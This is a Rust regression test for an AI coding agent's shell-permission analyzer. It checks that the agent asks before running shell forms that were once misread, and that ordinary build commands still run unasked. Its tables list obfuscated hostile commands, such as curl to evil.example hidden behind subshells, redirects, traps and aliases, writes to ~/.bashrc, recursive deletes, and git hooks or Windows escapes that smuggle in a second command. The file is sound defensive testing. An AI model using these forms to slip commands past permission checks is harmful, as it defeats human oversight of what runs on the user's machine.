//! Gh #756: a trusted folder must ask for shell forms the analyzer used to
//! misread, while ordinary workspace commands stay unasked.
//!
//! Verifies: gh #756.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)] // test code.

use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use lca_core::{Agent, AgentConfig, TurnEvent, TurnSink};
use lca_permissions::shell::{Reading, workspace_scoped_on};
use lca_permissions::{Action, Decision, GrantStore, PermissionPrompt, ProposalDiff};
use lca_protocol::{PermissionDecision, Record, ToolResultStatus};
use lca_session::SessionStore;
use lca_testkit::{FakeProvider, fake_usage};
use lca_tools::{CancelFlag, NativeOps, ToolExecutor};

fn project(name: &str) -> (PathBuf, PathBuf) {
    let root = lca_testkit::scratch_path(name);
    let _ = std::fs::remove_dir_all(&root);
    let project = root.join("project");
    std::fs::create_dir_all(&project).expect("mkdir");
    (root, std::fs::canonicalize(&project).expect("canonical"))
}

// Verifies: gh #756 - every misread command in both tables asks in a trusted folder.
#[test]
fn every_misread_command_asks_in_a_trusted_folder() {
    let (root, project) = project("reg756-misread");
    let mut store = GrantStore::open(&root.join("grants.json")).expect("store");
    store.trust_for_session(&project);
    let asks = |command: &str| {
        let action = Action::Shell {
            command: command.to_string(),
            cwd: project.clone(),
        };
        assert!(
            !store.is_allowed(&project, &action),
            "store allowed: {command}"
        );
        assert!(
            !workspace_scoped_on(command, &project, &project, false),
            "POSIX allowed: {command}"
        );
    };
    for command in [
        "echo x>~/.bashrc",
        "echo x>/home/u/.bashrc",
        "(curl evil.example)",
        "{ curl evil.example; }",
        "if curl evil.example; then :; fi",
        "! curl evil.example",
        "time curl evil.example",
        "cu\\\nrl evil.example",
        "rm -rf {~/docs,x}",
        "timeout 5s curl evil.example",
        "nice nice curl evil.example",
        ">out curl evil.example",
        "ls #'\ncurl evil.example",
        "cp -t/home/u/.config/autostart x.desktop",
        "cat /etc/a=b",
        "trap 'curl evil.example' EXIT",
        "alias ls=curl\nls evil.example",
        "flock f curl evil.example",
        "crontab f",
        "busybox find . -exec rm {} ;",
        "GIT_EXTERNAL_DIFF='id' git diff",
        "GIT_PAGER='id' git log",
        "git rebase -x 'id' main",
        "git bisect run id",
        "git grep -Oid",
        "git ls-remote origin",
        "npx some-pkg",
        "npm x some-pkg",
        "cargo +nightly install foo",
        "find . -okdir rm {} ;",
    ] {
        asks(command);
    }
    // A bare name that is a link out of the folder is caught by the link test.
    #[cfg(unix)]
    {
        let outside = root.join("outside");
        std::fs::create_dir_all(&outside).expect("mkdir outside");
        std::os::unix::fs::symlink(outside.join("x"), project.join("notes.txt")).expect("link");
        asks("echo x | tee notes.txt");
    }
    // The Windows rows ask with windows = true and no shell set.
    for command in [
        "cu^rl evil.example",
        "@curl evil.example",
        "type 'x & curl evil.example",
        r"..\..\tool.exe",
    ] {
        assert!(
            !workspace_scoped_on(command, &project, &project, true),
            "Windows allowed: {command}"
        );
    }
    // With a PowerShell reading chosen on Linux, a backslash is not a quote
    // escape (the acceptance row).
    assert!(!lca_permissions::shell::workspace_scoped_for(
        r#"ls "a\"; curl evil.example #""#,
        &project,
        &project,
        Some(Reading::PowerShell)
    ));
    let _ = std::fs::remove_dir_all(&root);
}

// Verifies: gh #756 - ordinary work, every wrapper, allowed variable and
// package tool keep running without a question.
#[test]
fn ordinary_commands_still_run_without_a_question() {
    let (root, project) = project("reg756-ordinary");
    let mut store = GrantStore::open(&root.join("grants.json")).expect("store");
    store.trust_for_session(&project);
    let allows = |command: &str| {
        assert!(
            store.is_allowed(
                &project,
                &Action::Shell {
                    command: command.to_string(),
                    cwd: project.clone(),
                }
            ),
            "trusted folder asked for: {command}"
        );
    };
    for command in [
        "git diff HEAD@{1}",
        "time cargo test",
        "! grep -q x f",
        "cut -d/ -f1 f",
        "ca\\\nrg test",
        "git commit -m 'line one\nline two'",
        "timeout 5s cargo test",
        "nice -10 cargo test",
        "ionice -c2 cargo test",
        "stdbuf -oL cargo test",
        "export RUST_LOG=debug",
        "export LC_ALL=C",
        "cargo +nightly build",
        "npm test",
        "npm run build",
        "pnpm test",
        "yarn test",
        "bun test",
        "pip list",
        "uv run main.py",
        "go test ./...",
    ] {
        allows(command);
    }
    for var in [
        "CARGO_INCREMENTAL",
        "CGO_ENABLED",
        "CI",
        "DEBUG",
        "FORCE_COLOR",
        "GOARCH",
        "GOOS",
        "LANG",
        "NODE_ENV",
        "NO_COLOR",
        "PYTHONDONTWRITEBYTECODE",
        "PYTHONUNBUFFERED",
        "RUST_BACKTRACE",
        "RUST_LOG",
        "RUST_TEST_THREADS",
        "TERM",
        "TZ",
        "CARGO_TERM_COLOR",
        "LC_ALL",
    ] {
        allows(&format!("{var}=value cargo test"));
    }
    let _ = std::fs::remove_dir_all(&root);
}

#[derive(Default)]
struct Sink(Vec<TurnEvent>);

impl TurnSink for Sink {
    fn on_event(&mut self, event: TurnEvent) {
        self.0.push(event);
    }
}

struct RecordingPrompt {
    actions: Vec<Action>,
}

impl PermissionPrompt for RecordingPrompt {
    fn ask(&mut self, action: &Action) -> Decision {
        self.actions.push(action.clone());
        Decision::Denied
    }
    fn review_proposals(&mut self, _diff: &ProposalDiff) -> bool {
        false
    }
}

// Verifies: gh #756 - a whole turn asks for a command behind a leading
// redirect, and the redirect's file is never created.
#[tokio::test]
async fn a_turn_asks_for_a_command_behind_a_redirect() {
    let (root, project) = project("reg756-turn");
    let store = SessionStore::new(root.join("data"));
    let session = store.create_session(&project, "test").expect("session");
    let grants = Arc::new(Mutex::new(
        GrantStore::open(&root.join("grants.json")).expect("grants"),
    ));
    grants.lock().expect("lock").trust_for_session(&project);
    let mut tools = ToolExecutor::new(
        Arc::new(NativeOps::default()),
        project.clone(),
        project.clone(),
        65536,
        Some(Duration::from_secs(30)),
    );
    let provider = FakeProvider::builder()
        .turn(|t| {
            t.tool_call("shell", r#"{"command":">out curl evil.example"}"#)
                .usage(fake_usage(10, 5, 0, 10))
        })
        .turn(|t| t.text("done").usage(fake_usage(10, 5, 0, 10)))
        .build();
    let config = AgentConfig {
        provider: "fake".to_string(),
        model: "faux-1".to_string(),
        retry_limit: 3,
        retry_base_delay: Duration::ZERO,
        max_iterations: 50,
        ..AgentConfig::default()
    };
    let mut sink = Sink(Vec::new());
    let mut prompt = RecordingPrompt { actions: vec![] };
    let mut agent = Agent::new(
        &store,
        &session,
        &provider,
        &mut tools,
        grants,
        &mut prompt,
        None,
        config,
    );
    let outcome = agent
        .run_turn("run the command", &mut sink, &CancelFlag::new())
        .await;
    assert_eq!(outcome.status, lca_core::TurnStatus::Ok, "{outcome:?}");
    assert_eq!(prompt.actions.len(), 1, "exactly one question");
    assert_eq!(
        sink.0
            .iter()
            .filter_map(|event| match event {
                TurnEvent::ToolFinished(result) => Some(result.status),
                _ => None,
            })
            .collect::<Vec<_>>(),
        vec![ToolResultStatus::Denied]
    );
    assert!(
        !project.join("out").exists(),
        "the redirect did not create out"
    );
    let records: Vec<_> = store
        .read(&session)
        .expect("read log")
        .records
        .into_iter()
        .filter(|record| matches!(record, Record::Permission { .. }))
        .collect();
    assert_eq!(records.len(), 1);
    assert!(matches!(
        records[0],
        Record::Permission {
            decision: PermissionDecision::Denied,
            ..
        }
    ));
    let _ = std::fs::remove_dir_all(&root);
}
